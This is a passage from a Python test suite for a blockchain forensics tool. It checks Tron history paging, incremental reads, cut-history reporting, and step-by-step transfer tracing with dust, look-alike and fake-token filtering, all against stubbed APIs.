          len(calls90) == 25 and ehist91.cut and not ehist91.complete and erows91 == []
          and (ehist91.pages, ehist91.rows, ehist91.dust, ehist91.calls) == (5, 5000, 5000, 5000),
          f"{len(calls90)} {ehist91}")

    busy91 = [tx90(i, LH91, VH91, 50 * 10 ** 6) for i in range(3000)]
    tron87._get = serve91(lambda p: busy91)
    calls90.clear()
    brows91, bhist91 = chains._tron_native(VICTIM91, 1000)
    check("busy TRX wallet: 1000 counting rows in 5 requests, not cut",
          len(calls90) == 5 and len(brows91) == 1000 and not bhist91.cut and bhist91.pages == 1
          and bhist91.calls == 0, f"{len(calls90)} {bhist91}")

    small91 = [tx90(i, VH91, LH91, 1) for i in range(1000)]
    tron87._get = serve91(lambda p: small91)
    calls90.clear()
    chains._tron_native(VICTIM91, 1000)
    check("the address's own small sends count", len(calls90) == 5, str(len(calls90)))
finally:
    tron87._get, chains.HISTORY_PAGES = saved91

section("92. A cut native TRX history is stored, read offline and said in the tree, graph and case file (add-trx-history-paging 2.1)")
real92 = store.DB_PATH
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr92-")) / "transfers.sqlite"
dir92 = Path(tempfile.mkdtemp(prefix="cr92r-"))
saved92 = (tron87._get, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES,
           prices73.native_price, prices73.token_price, dict(chains._READS),
           chains.balance, assess78.assess, freeze78.check, freeze78.stored)
def endless92(p):
    """Full requests of fresh USDT contract calls by VICTIM91, dated 2025-02-22."""
    start = int(p.get("fingerprint") or 0)
    out = [None] * start
    for j in range(200):
        t = tx90(start + j, VH91, LH91, 0, "TriggerSmartContract")
        t["block_timestamp"] = 1740200000 * 1000
        out.append(t)
    return out
def native_only92(get):
    def g(path, params=None, timeout=30):
        if not path.endswith(f"{VICTIM91}/transactions"):
            return {"data": []}
        return get(path, params, timeout)
    return g
try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = True, False, False, 5
    chains._READS.clear()
    prices73.native_price = lambda chain: None
    prices73.token_price = lambda *a, **k: None
    chains.balance = lambda address, chain="eth": 0.0
    assess78.assess = lambda *a, **k: {"assessment": "fixture", "risk": 0, "confidence": "low"}
    freeze78.check = lambda *a, **k: []
    freeze78.stored = lambda *a, **k: []
    tron87._get = native_only92(serve91(endless92))
    calls90.clear()
    first92 = chains.transfers(VICTIM91, "tron", limit=1000)
    rec92 = store.history("tron", VICTIM91, "")
    check("native Tron read: 25 requests, cut, its History stored under \"\" with the contract calls",
          len(calls90) == 25 and first92 == [] and rec92 and rec92["cut"]
          and (rec92["pages"], rec92["rows"], rec92["dust"], rec92["calls"]) == (5, 5000, 5000, 5000)
          and rec92["newest_block"] is None and not rec92["complete"], str(rec92))
    check("store version 11 or later", store._conn().execute("PRAGMA user_version").fetchone()[0] >= 11)
    check("history_cut answers native Tron from this process's read",
          (chains.history_cut(VICTIM91, "tron", "") or {}).get("calls") == 5000)

    tron87._get = dead75
    chains._READS.clear()
    chains.OFFLINE = True
    c92 = Console77(record=True, width=400, file=io.StringIO())
    c92.print(trace73.build_tree(VICTIM91, "tron", 1, 3, None))
    t92 = " ".join(c92.export_text().split())
    note92 = "history cut: read 5 pages (5000 transactions, 5000 of them dust or contract calls) back to 2025-02-22"
    check("--offline: the same cut in the tree, no request", note92 in t92 and "raise --history-pages" in t92, t92[:300])
    chains.OFFLINE = False

    chains.USE_STORE = False
    chains._READS.clear()
    tron87._get = native_only92(serve91(endless92))
    g92 = trace73.build_graph(VICTIM91, "tron", 1, 3, None)
    cut92 = next(n for n in g92["nodes"] if n["root"]).get("history_cut") or {}
    check("graph node and top level carry the native Tron cut",
          (cut92.get("pages"), cut92.get("rows"), cut92.get("dust"), cut92.get("token"), cut92.get("calls"))
          == (5, 5000, 5000, False, 5000) and [c["address"] for c in g92["history_cut"]] == [VICTIM91], str(cut92))
    chains._READS.clear()
    p92 = report78.generate(VICTIM91, "tron", 1, 3, dir92, None)
    js92 = json78.loads(p92["json"].read_text(encoding="utf-8"))
    md92 = p92["md"].read_text(encoding="utf-8")
    check("report --chain tron lists the cut native history",
          [c.get("address") for c in js92.get("history_cut") or []] == [VICTIM91]
          and "5 pages, 5000 transactions, 5000 of them dust or contract calls, back to 2025-02-22" in md92,
          str(js92.get("history_cut")))

    chains.USE_STORE = True
    chains.FORCE_FRESH = True
    calls90.clear()
    chains.transfers(VICTIM91, "tron", limit=1000)
    check("--fresh re-reads the native history from the top", len(calls90) == 25 and "fingerprint" not in calls90[0][1])
    chains.FORCE_FRESH = False

    evm92 = chains.cut_summary({"pages": 5, "rows": 5000, "dust": 4982, "oldest_ts": 1740200000})
    check("EVM and TRC-20 wording unchanged",
          "(5000 transactions, 4982 of them dust)" in evm92["note"] and evm92["calls"] == 0
          and "dust or fake tokens" in chains.cut_summary({"pages": 5, "rows": 5, "dust": 5, "calls": 3}, token=True)["note"])
finally:
    store.DB_PATH = real92
    (tron87._get, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES,
     prices73.native_price, prices73.token_price, reads92,
     chains.balance, assess78.assess, freeze78.check, freeze78.stored) = saved92
    chains._READS.clear(); chains._READS.update(reads92)

# ---------------------------------------------------------------- Tron increments
section("93. TronGrid requests take min_timestamp only when given (add-tron-incremental-reads 1.1)")
saved93 = tron87._get
tron87._get = get90
try:
    calls90.clear()
    tron87.native_page("TVictim")
    tron87.token_page("TVictim", contract="TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t")
    check("plain first requests unchanged",
          calls90[0][1] == {"limit": 200}
          and calls90[1][1] == {"limit": 200, "contract_address": "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"},
          str(calls90))
    calls90.clear()
    tron87.native_page("TVictim", min_timestamp=1740200001000, fingerprint="fp2")
    tron87.token_page("TVictim", contract="TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", min_timestamp=1740200001000)
    check("min_timestamp sent with the cursor and the contract",
          calls90[0][1] == {"limit": 200, "min_timestamp": 1740200001000, "fingerprint": "fp2"}
          and calls90[1][1] == {"limit": 200, "contract_address": "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t",
                                "min_timestamp": 1740200001000}, str(calls90))
finally:
    tron87._get = saved93

section("94. An increment reads past --limit until the stored part, cut only at the cap (add-tron-incremental-reads 1.2)")
def serve94(items):
    """TronGrid over `items` (newest first), honouring min_timestamp and the cursor."""
    def get(path, params=None, timeout=30):
        p = dict(params or {})
        calls90.append((path, p))
        pool = [t for t in items if t["block_timestamp"] >= p.get("min_timestamp", 0)]
        start = int(p.get("fingerprint") or 0)
        page = pool[start:start + p.get("limit", 200)]
        return {"data": page, "meta": {"fingerprint": str(start + len(page))} if page else {}}
    return get
# 1500 counting TRX rows newer than T, then 500 older ones (tx90: item i at 3,000,000 - i s)
busy94 = [tx90(i, LH91, VH91, 50 * 10 ** 6) for i in range(2000)]
T94 = 3_000_000 - 1500          # the newest stored item: item 1500
saved94 = (tron87._get, chains.HISTORY_PAGES)
try:
    chains.HISTORY_PAGES = 5
    tron87._get = serve94(busy94)
    calls90.clear()
    prow94, phist94 = chains._tron_native(VICTIM91, 1000)
    check("a plain read records the newest item's time and stops at --limit",
          len(calls90) == 5 and phist94.newest_ts == 3_000_000 and "min_timestamp" not in calls90[0][1],
          f"{len(calls90)} {phist94}")
    calls90.clear()
    irow94, ihist94 = chains._tron_native(VICTIM91, 1000, since=T94)
    check("increment: min_timestamp = (T+1)*1000, read until a short request past --limit",
          all(c[1].get("min_timestamp") == (T94 + 1) * 1000 for c in calls90)
          and len(calls90) == 8 and len(irow94) == 1500 and ihist94.complete and not ihist94.cut
          and ihist94.newest_ts == 3_000_000, f"{len(calls90)} {len(irow94)} {ihist94}")

    def endless94(path, params=None, timeout=30):
        p = dict(params or {})
        calls90.append((path, p))
        start = int(p.get("fingerprint") or 0)
        return {"data": [tx90(start + j, VH91, LH91, 0, "TriggerSmartContract") for j in range(200)],
                "meta": {"fingerprint": str(start + 200)}}
    tron87._get = endless94
    calls90.clear()
    erow94, ehist94 = chains._tron_native(VICTIM91, 1000, since=T94)
    check("an endless increment is cut at the cap: 25 requests",
          len(calls90) == 25 and ehist94.cut and not ehist94.complete and ehist94.rows == 5000,
          f"{len(calls90)} {ehist94}")

    usdt94 = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"
    tokens94 = [{"transaction_id": f"u{i}", "block_timestamp": (3_000_000 - i) * 1000, "type": "Transfer",
                 "from": "TPayer", "to": VICTIM91, "value": str(50 * 10 ** 6),
                 "token_info": {"address": usdt94, "decimals": 6, "symbol": "USDT"}} for i in range(2000)]
    tron87._get = serve94(tokens94)
    calls90.clear()
    trow94, thist94 = chains._tron_token(VICTIM91, usdt94, 1000, since=T94)
    check("TRC-20 increment: contract and min_timestamp sent, read until short",
          calls90[0][1].get("contract_address") == usdt94
          and calls90[0][1].get("min_timestamp") == (T94 + 1) * 1000
          and len(trow94) == 1500 and thist94.complete and thist94.newest_ts == 3_000_000,
          f"{calls90[0]} {len(trow94)} {thist94}")
finally:
    tron87._get, chains.HISTORY_PAGES = saved94

section("95. A stale Tron record is extended by time and joined with the stored part (add-tron-incremental-reads 2.1)")
real95 = store.DB_PATH
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr95-")) / "transfers.sqlite"
saved95 = (tron87._get, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES,
           dict(chains._READS))
def stale95():
    c = store._conn()
    c.execute("UPDATE fetched SET fetched_at = fetched_at - 200000")
    c.commit()
    c.close()
def mins95():
    return [c[1].get("min_timestamp") for c in calls90]
try:
    chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES = True, False, False, 5
    chains._READS.clear()
    check("store version 12 or later, fetched.newest_ts",
          store._conn().execute("PRAGMA user_version").fetchone()[0] >= 12 and "newest_ts" in store.HISTORY_COLUMNS)

    # a wallet: 30 TRX outflows and 60 contract calls (items 0-89, newest at 3,000,000 s)
    pool95 = [tx90(i, VH91, DH91[i % 30], 1000 * 10 ** 6) if i % 3 == 0 else
              tx90(i, VH91, LH91, 0, "TriggerSmartContract") for i in range(90)]
    tron87._get = serve94(pool95)
    calls90.clear()
    chains.transfers(VICTIM91, "tron", limit=1000)
    rec95 = store.history("tron", VICTIM91, "")
    check("a plain read stores its newest time",
          len(calls90) == 1 and rec95["newest_ts"] == 3_000_000 and (rec95["rows"], rec95["calls"]) == (90, 60),
          str(rec95))

    # 40 newer items: 10 TRX in, 30 calls (items -40..-1)
    pool95[:0] = [tx90(i, LH91, VH91, 20 * 10 ** 6) if i % 4 == 0 else
                  tx90(i, VH91, LH91, 0, "TriggerSmartContract") for i in range(-40, 0)]
    stale95()
    calls90.clear()
    rows95 = chains.transfers(VICTIM91, "tron", limit=1000)
    rec95 = store.history("tron", VICTIM91, "")
    check("native increment: one request from T+1 s, stored rows joined, counts summed",
          mins95() == [3_000_001_000] and len(rows95) == 40 and rec95["newest_ts"] == 3_000_040
          and (rec95["rows"], rec95["calls"], rec95["dust"]) == (130, 90, 90) and rec95["complete"]
          and not rec95["cut"] and rec95["oldest_ts"] == 3_000_000 - 89,
          f"{mins95()} {len(rows95)} {rec95}")

    # a cut record: 6000 contract calls below 3 TRX outflows (items 0..6002)
    vic95 = tron87.hex_to_base58(hex90(0xC0FFEE))
    vh95 = hex90(0xC0FFEE)
    cutpool95 = [tx90(i, vh95, LH91, 0, "TriggerSmartContract") for i in range(6000)]
    tron87._get = serve94(cutpool95)
    calls90.clear()
    chains.transfers(vic95, "tron", limit=1000)
    crec95 = store.history("tron", vic95, "")
    check("the cut record", len(calls90) == 25 and crec95["cut"] and crec95["rows"] == 5000, str(crec95))
    cutpool95[:0] = [tx90(i, LH91, vh95, 20 * 10 ** 6) for i in range(-40, 0)]
    stale95()
    calls90.clear()
    chains.transfers(vic95, "tron", limit=1000)
    crec2 = store.history("tron", vic95, "")
    check("a stored cut survives an extension: same pages and date, 40 more transactions",
          len(calls90) == 1 and crec2["cut"] and crec2["pages"] == 5 and crec2["rows"] == 5040
          and crec2["oldest_ts"] == crec95["oldest_ts"] and crec2["newest_ts"] == 3_000_040, str(crec2))
    chains._READS.clear()
    check("history_cut still reports it", (chains.history_cut(vic95, "tron", "") or {}).get("rows") == 5040)

    # a gap: 6000 newer calls than the stored part
    cutpool95[:0] = [tx90(i, vh95, LH91, 0, "TriggerSmartContract") for i in range(-6040, -40)]
    stale95()
    calls90.clear()
    chains.transfers(vic95, "tron", limit=1000)
    grec95 = store.history("tron", vic95, "")
    check("a cut increment leaves a gap: the record is the increment's, cut",
          len(calls90) == 25 and grec95["cut"] and (grec95["pages"], grec95["rows"], grec95["calls"]) == (5, 5000, 5000)
          and grec95["oldest_ts"] > 3_000_040 and grec95["newest_ts"] == 3_006_040, str(grec95))

    # TRC-20: a USDT record extended
    usdt95 = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"
    def tok95(i, frm, to, units):
        return {"transaction_id": f"u{i}", "block_timestamp": (3_000_000 - i) * 1000, "type": "Transfer",
                "from": frm, "to": to, "value": str(units),
                "token_info": {"address": usdt95, "decimals": 6, "symbol": "USDT"}}
    tpool95 = [tok95(i, VICTIM91, "TDest", 10_000 * 10 ** 6) for i in range(20)]
    tron87._get = serve94(tpool95)
    usdt_asset95 = {"contract": usdt95, "symbol": "USDT"}
    chains.transfers(VICTIM91, "tron", limit=1000, asset=usdt_asset95)
    tpool95[:0] = [tok95(i, LOOK91, VICTIM91, 1) for i in range(-5, 0)]      # 0.000001 USDT dust
    stale95()
    calls90.clear()
    trows95 = chains.transfers(VICTIM91, "tron", limit=1000, asset=usdt_asset95)
    trec95 = store.history("tron", VICTIM91, usdt95.lower())
    check("TRC-20 increment: contract and min_timestamp sent, 25 rows, dust recomputed",
          len(calls90) == 1 and calls90[0][1].get("contract_address") == usdt95
          and calls90[0][1].get("min_timestamp") == 3_000_001_000 and len(trows95) == 25
          and (trec95["rows"], trec95["dust"]) == (25, 5) and trec95["newest_ts"] == 3_000_005, str(trec95))

    # an old record without newest_ts, --fresh, --offline
    c95 = store._conn()
    c95.execute("UPDATE fetched SET newest_ts = NULL WHERE address = ?", (VICTIM91,))
    c95.commit(); c95.close()
    stale95()
    tron87._get = serve94(pool95)
    calls90.clear()
    chains.transfers(VICTIM91, "tron", limit=1000)
    check("a record without newest_ts is read from the top", mins95() == [None], str(mins95()))
    stale95()
    chains.FORCE_FRESH = True
    calls90.clear()
    chains.transfers(VICTIM91, "tron", limit=1000)
    check("--fresh reads from the top", mins95() == [None], str(mins95()))
    chains.FORCE_FRESH = False
    stale95()
    chains.OFFLINE = True
    tron87._get = dead75
    orows95 = chains.transfers(VICTIM91, "tron", limit=1000)
    check("--offline: stored rows, no request", len(orows95) == 40)
    chains.OFFLINE = False
finally:
    store.DB_PATH = real95
    (tron87._get, chains.USE_STORE, chains.OFFLINE, chains.FORCE_FRESH, chains.HISTORY_PAGES, reads95) = saved95
    chains._READS.clear(); chains._READS.update(reads95)

section("96. Step tracing: transfer keys, direction, pages and counterparty groups (add-step-trace-ui 1.1)")
from chainrecon import steptrace
A96 = "0x" + "a" * 40
B96 = "0x" + "B" * 40            # mixed case: keys and counterparties use norm_addr
C96 = "0x" + "c" * 40
USDT96 = "0xdAC17F958D2ee523a2206206994597C13D831ec7"
rows96 = [
    # one transaction moves USDT twice from A to B, and once ETH
    {"hash": "0xt1", "from": A96, "to": B96, "value": 5.0, "timestamp": 100, "symbol": "USDT", "contract": USDT96},
    {"hash": "0xt1", "from": A96, "to": B96, "value": 3.0, "timestamp": 100, "symbol": "USDT", "contract": USDT96},
    {"hash": "0xt1", "from": A96, "to": B96, "value": 1.0, "timestamp": 100, "symbol": "ETH"},
    {"hash": "0xt2", "from": C96, "to": A96, "value": 2.0, "timestamp": 300, "symbol": "ETH"},
    {"hash": "0xt3", "from": A96, "to": B96, "value": 4.0, "timestamp": 200, "symbol": "ETH"},
]
k96 = [r["key"] for r in steptrace.keyed(rows96, "eth")]
b96 = B96.lower()
check("two moves of one token in one transaction get :0 and :1",
      sorted(k96[:2]) == [f"0xt1:{A96}:{b96}:{USDT96.lower()}:0", f"0xt1:{A96}:{b96}:{USDT96.lower()}:1"]
      and k96[1].endswith(":0") and k96[0].endswith(":1"), str(k96[:2]))
check("native rows have an empty contract part; all keys differ",
      k96[2] == f"0xt1:{A96}:{b96}::0" and len(set(k96)) == len(k96), str(k96))
# the same transfer listed from B's side, in another order and with B spelled in lower case
fromB96 = [dict(rows96[i], to=b96) for i in (4, 2, 1, 0)]
kB96 = {r["key"] for r in steptrace.keyed(fromB96, "eth")}
check("a transfer listed from both ends has one key", kB96 == {k96[0], k96[1], k96[2], k96[4]}, str(kB96))
ann96 = steptrace.annotate(rows96, A96, "eth")
check("direction and counterparty per row",
      [(r["direction"], r["counterparty"]) for r in ann96]
      == [("out", b96)] * 3 + [("in", C96)] + [("out", b96)]
      and all(r["cp_type"] == "unknown" and r["noise"] is None for r in ann96), str(ann96[:1]))
ch96 = steptrace.chronology(ann96, page=1, per_page=2)
check("chronology: newest first, page cut, pages_total = ceil(total / per_page)",
      [r["hash"] for r in ch96["rows"]] == ["0xt2", "0xt3"]
      and (ch96["total"], ch96["page"], ch96["per_page"], ch96["pages_total"]) == (5, 1, 2, 3), str(ch96))
check("last page holds the rest; an empty listing has 0 pages",
      len(steptrace.chronology(ann96, 3, 2)["rows"]) == 1 and steptrace.chronology([], 1, 50)["pages_total"] == 0)
g96 = steptrace.groups(ann96)
gk96 = [(g["counterparty"], g["direction"], g["symbol"], g["count"], g["total"]) for g in g96]
check("groups never add different symbols; most transfers first",
      gk96 == [(b96, "out", "USDT", 2, 8.0), (b96, "out", "ETH", 2, 5.0), (C96, "in", "ETH", 1, 2.0)]
      and (g96[1]["first"], g96[1]["last"]) == (100, 200) and set(g96[0]["keys"]) == {k96[0], k96[1]}, str(gk96))
li96 = steptrace.listing(rows96, A96, "eth", view="counterparty", direction="out", only=B96)
check("listing filters by direction and counterparty before grouping",
      li96["total"] == 2 and all(g["counterparty"] == b96 for g in li96["groups"]), str(li96))
check("listing direction=in keeps only incoming rows",
      [r["hash"] for r in steptrace.listing(rows96, A96, "eth", direction="in")["rows"]] == ["0xt2"])

# UTXO rows and CoinJoin rows from the stubbed Bitcoin fetcher (history of section 61)
saved96 = {n: getattr(bitcoin, n) for n in ("transfers", "change", "raw_txs")}
store96 = chains.USE_STORE
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": H61
try:
    chains.USE_STORE = False
    brows96 = steptrace.annotate(chains.transfers(ME61, "btc", limit=100), ME61, "btc")
    cj96 = [r for r in brows96 if r.get("kind") == "coinjoin"]
    plain96 = [r for r in brows96 if not r.get("kind")]
    check("UTXO rows get keys; CoinJoin rows coinjoin:<hash>:<n>",
          brows96 and all(r.get("key") for r in brows96) and len({r["key"] for r in brows96}) == len(brows96)
          and cj96 and all(r["key"].startswith(f"coinjoin:{r['hash']}:") for r in cj96)
          and all(r["key"].startswith(f"{r['hash']}:") for r in plain96), str([r["key"] for r in brows96]))
    check("UTXO directions: paid TO61, funded by FUND61",
          any(r["direction"] == "out" and r["counterparty"] == TO61 for r in plain96)
          and any(r["direction"] == "in" and r["counterparty"] == FUND61 for r in plain96))
    check("CoinJoin rows are left out of counterparty groups",
          sum(g["count"] for g in steptrace.groups(brows96)) == len(plain96))
finally:
    for n96, f96 in saved96.items():
        setattr(bitcoin, n96, f96)
    chains.USE_STORE = store96

section("97. Step tracing: noise hidden in the panel, counted by reason (add-step-trace-ui 1.2)")
D97 = "0x" + "d" * 40                          # unknown dust sender
E97 = "0x" + "e" * 40                          # the address itself sends dust here
L97 = "0x" + "bbbb" + "1" * 32 + "bbbb"        # strong look-alike of B96 (4 + 4 characters)
W97 = "0xb" + "2" * 37 + "bb"                  # weak look-alike of B96 (1 + 2 characters)
FAKE97 = "0x" + "f" * 40                       # a "USDT" that is not the real contract
rows97 = [
    {"hash": "0xp1", "from": A96, "to": B96, "value": 4.0, "timestamp": 100, "symbol": "ETH"},
    {"hash": "0xd1", "from": D97, "to": A96, "value": 0.00001, "timestamp": 110, "symbol": "ETH"},
    {"hash": "0xd2", "from": A96, "to": E97, "value": 0.00001, "timestamp": 120, "symbol": "ETH"},
    {"hash": "0xl1", "from": L97, "to": A96, "value": 0.0, "timestamp": 130, "symbol": "ETH"},
    {"hash": "0xw1", "from": W97, "to": A96, "value": 0.0, "timestamp": 140, "symbol": "ETH"},
    {"hash": "0xw2", "from": W97, "to": A96, "value": 3.0, "timestamp": 150, "symbol": "ETH"},
    {"hash": "0xf1", "from": D97, "to": A96, "value": 1000.0, "timestamp": 160, "symbol": "USDT",
     "contract": FAKE97},
    {"hash": "0xr1", "from": C96, "to": A96, "value": 2.0, "timestamp": 170, "symbol": "ETH"},
]
show97 = steptrace.listing(rows97, A96, "eth", noise="show", per_page=200)
why97 = {r["hash"]: r["noise"] for r in show97["rows"]}
check("dust received is dust; dust the address sent is kept",
      why97["0xd1"] == "dust" and why97["0xd2"] is None, str(why97))
check("zero-value transfer from a look-alike of a paid counterparty is lookalike",
      why97["0xl1"] == "lookalike" and why97["0xp1"] is None, str(why97))
check("weak resemblance counts only for bait: zero row lookalike, a real payment kept",
      why97["0xw1"] == "lookalike" and why97["0xw2"] is None, str(why97))
check("counterfeit token is fake_token (before dust or look-alike); a plain payment is kept",
      why97["0xf1"] == "fake_token" and why97["0xr1"] is None, str(why97))
hide97 = steptrace.listing(rows97, A96, "eth", per_page=200)
check("noise=hide (default) drops classified rows and counts them by reason",
      [r["hash"] for r in hide97["rows"]] == ["0xr1", "0xw2", "0xd2", "0xp1"]
      and hide97["hidden"] == {"fake_token": 1, "lookalike": 2, "dust": 1}
      and hide97["total"] == 4 and show97["total"] == 8 and show97["hidden"] == hide97["hidden"], str(hide97))
check("hidden counts follow the direction filter; look-alikes judged on the whole listing",
      steptrace.listing(rows97, A96, "eth", direction="in")["hidden"] == {"fake_token": 1, "lookalike": 2, "dust": 1}
      and steptrace.listing(rows97, A96, "eth", direction="out")["hidden"] == {"fake_token": 0, "lookalike": 0, "dust": 0})
paid97 = rows97 + [{"hash": "0xp2", "from": A96, "to": L97, "value": 5.0, "timestamp": 180, "symbol": "ETH"}]
pw97 = {r["hash"]: r["noise"] for r in steptrace.listing(paid97, A96, "eth", noise="show", per_page=200)["rows"]}
check("once the address paid a look-alike for real, it is a paid counterparty: payment shown, bait only dust",
      pw97["0xp2"] is None and pw97["0xl1"] == "dust", str(pw97))
usdt97 = {"contract": USDT96, "symbol": "USDT", "stable": True}
tok97 = [{"hash": "0xs1", "from": D97, "to": A96, "value": 0.5, "timestamp": 1, "symbol": "USDT", "contract": USDT96},
         {"hash": "0xs2", "from": C96, "to": A96, "value": 50.0, "timestamp": 2, "symbol": "USDT", "contract": USDT96}]
tl97 = steptrace.listing(tok97, A96, "eth", asset=usdt97)
check("stablecoin listing: under a dollar received is dust, the real token is not fake",
      [r["hash"] for r in tl97["rows"]] == ["0xs2"] and tl97["hidden"]["dust"] == 1
      and tl97["hidden"]["fake_token"] == 0, str(tl97))


section("98. Step tracing: GET /api/transfers checks its parameters and pages the listing (add-step-trace-ui 1.3)")
from chainrecon import webapp as web98, trace as trace98, store as store98
import tempfile as tempfile98
from pathlib import Path as Path98
saved98 = (chains.transfers, trace98.history_cut, chains.USE_STORE, chains.OFFLINE, store98.DB_PATH)
seen98 = []


def transfers98(address, chain="eth", limit=1000, oldest_first=False, asset=None, fresh=False):
    seen98.append((address, chains.history_pages(), asset))
    many = [{"hash": f"0xm{i}", "from": A96 if i % 2 else C96, "to": C96 if i % 2 else A96,
             "value": 1.0 + i, "timestamp": 1000 + i, "symbol": "ETH"} for i in range(120)]
    return many + [dict(r) for r in rows97]


try:
    chains.transfers = transfers98
    trace98.history_cut = lambda a, c, asset=None: (
        {"pages": 3, "note": "history cut: read 3 pages"} if a == A96 else None)
    c98 = web98.create_app().test_client()
    base98 = f"/api/transfers?address={A96}&chain=eth"
    for q98, word98 in (("address=0x12&chain=eth", "not an eth address"), (f"{base98[15:]}&pages=50", "1 to 20"),
                        (f"{base98[15:]}&per_page=500", "1 to 200"), (f"{base98[15:]}&per_page=0", "1 to 200"),
                        (f"{base98[15:]}&per_page=x", "1 to 200"), (f"{base98[15:]}&page=0", "page"),
                        (f"{base98[15:]}&view=tree", "view"), (f"{base98[15:]}&direction=up", "direction"),
                        (f"{base98[15:]}&noise=all", "noise"), (f"{base98[15:]}&counterparty=nope", "not an eth")):
        r = c98.get("/api/transfers?" + q98)
        check(f"/api/transfers?{q98.split('&')[-1]} -> 400 JSON ({word98})",
              r.status_code == 400 and word98 in (r.get_json() or {}).get("error", ""), r.data[:200])
    check("a refused request never reached the reader", seen98 == [], str(seen98))
    r = c98.get(base98, headers={"Sec-Fetch-Site": "cross-site"})
    check("/api/transfers from another site -> 403", r.status_code == 403 and seen98 == [])
    j98 = c98.get(base98 + "&pages=7").get_json()
    check("defaults: 50 rows newest first, pages_total = ceil(total / 50), cap 7 reaches the reader",
          len(j98["rows"]) == 50 and j98["per_page"] == 50 and j98["page"] == 1
          and j98["total"] == 124 and j98["pages_total"] == 3
          and [r["timestamp"] for r in j98["rows"]] == sorted((r["timestamp"] for r in j98["rows"]), reverse=True)
          and seen98[-1][1] == 7, str({k: v for k, v in j98.items() if k != "rows"}))
    check("rows carry the listing fields; symbol, hidden counts, history_cut",
          all(set(r) >= {"key", "hash", "from", "to", "direction", "counterparty", "value", "symbol",
                         "timestamp", "noise", "cp_label", "cp_type"} for r in j98["rows"])
          and j98["symbol"] == "ETH" and j98["hidden"] == {"fake_token": 1, "lookalike": 2, "dust": 1}
          and j98["history_cut"]["note"].startswith("history cut") and j98["note"] is None, str(j98["hidden"]))
    j98 = c98.get(base98 + "&page=3&per_page=50").get_json()
    check("the last page holds the rest", len(j98["rows"]) == 24 and j98["page"] == 3, str(len(j98["rows"])))
    j98 = c98.get(base98 + "&per_page=200&noise=show&direction=in").get_json()
    check("noise=show and direction=in", j98["total"] == 60 + 6 and all(r["direction"] == "in" for r in j98["rows"])
          and any(r["noise"] == "dust" for r in j98["rows"]), str(j98["total"]))
    j98 = c98.get(base98 + f"&view=counterparty&counterparty={C96}").get_json()
    check("counterparty view filtered to one counterparty: groups per direction, keys of their rows",
          j98["view"] == "counterparty" and "rows" not in j98
          and sorted((g["direction"], g["count"]) for g in j98["groups"]) == [("in", 61), ("out", 60)]
          and all(len(g["keys"]) == g["count"] and g["counterparty"] == C96 for g in j98["groups"]),
          str([(g["direction"], g["count"]) for g in j98.get("groups", [])]))
    j98 = c98.get(base98 + "&asset=usdt").get_json()
    check("asset reaches the reader and names the symbol",
          seen98[-1][2] and seen98[-1][2]["symbol"] == "USDT" and j98["symbol"] == "USDT", str(seen98[-1]))

    # --offline, an address never stored: an empty listing with a note, not an error
    chains.transfers = saved98[0]
    store98.DB_PATH = Path98(tempfile98.mkdtemp(prefix="cr98-")) / "transfers.sqlite"
    chains.USE_STORE, chains.OFFLINE = True, True
    r = c98.get(f"/api/transfers?address={'0x' + '9' * 40}&chain=eth")
    j98 = r.get_json() or {}
    check("offline, nothing stored: 200, empty listing, note says so",
          r.status_code == 200 and j98.get("rows") == [] and j98.get("total") == 0
          and j98.get("pages_total") == 0 and j98.get("note") == "offline: nothing stored for this address", str(j98))
finally:
    (chains.transfers, trace98.history_cut, chains.USE_STORE, chains.OFFLINE, store98.DB_PATH) = saved98


# ---------------------------------------------------------------- add-step-trace-ui 2.1
section("99. Step tracing: the page's mode switch, journal and Undo (add-step-trace-ui 2.1)")
import re as re99
html99 = (Path(__file__).parent / "src/chainrecon/web/index.html").read_text(encoding="utf-8")

def js_fn99(name):
    """Body of a top-level function in the page script, up to the next top-level declaration."""
    m = re99.search(r"\n(?:async )?function " + name + r"\(.*?(?=\n(?:async function |function |const |let |\$\())", html99, re99.S)
    return m.group(0) if m else ""

check("a mode switch offers Auto trace and Step by step",
      re99.search(r'<select id="mode"[^>]*>\s*<option value="auto">Auto trace</option>\s*<option value="step">Step by step</option>', html99)
      is not None)
start99, run99 = js_fn99("startSteps"), js_fn99("run")
check("step mode starts from the seed alone and never calls /api/trace",
      "steps:[]" in start99 and "redraw()" in start99 and "/api/trace" not in start99, start99[:200])
check("Investigate branches to step mode before the trace request",
      0 < run99.find("startSteps(a)") < run99.find("/api/trace"), str((run99.find("startSteps(a)"), run99.find("/api/trace"))))
check("the auto trace is kept whole as step 0 of the journal",
      "steps:[{auto:true,address:seed,graph:g}]" in run99)
graph99 = js_fn99("journalGraph")
check("the drawn graph is recomputed from the seed and the steps: arrows per (from, to, symbol), levels from the seed",
      "${from}|${to}|${r.symbol}" in graph99 and "new Map([[J.seed,0]])" in graph99
      and "link(a.from,a.to,1); link(a.to,a.from,-1)" in graph99, graph99[:120])
check("an auto-trace arrow is not counted twice by rows added on top of it", "if(a.auto||a.heuristic) continue;" in graph99)
undo99, add99 = js_fn99("undoStep"), js_fn99("addStep")
check("Undo pops exactly the last step and redraws; it never removes step 0",
      "journal.steps.pop()" in undo99 and "redraw()" in undo99 and "if(!canUndo()) return;" in undo99
      and "journal.steps.length>journalBase()" in html99 and 'id="undo"' in html99)
check("a step keeps only transfers not already on the graph",
      "!have.has(r.key)" in add99 and "journal.steps.push(" in add99)
check("a new investigation starts a new journal", "journal=null; syncUndo();" in run99)
free99, spread99 = js_fn99("freeLayout"), js_fn99("spread")
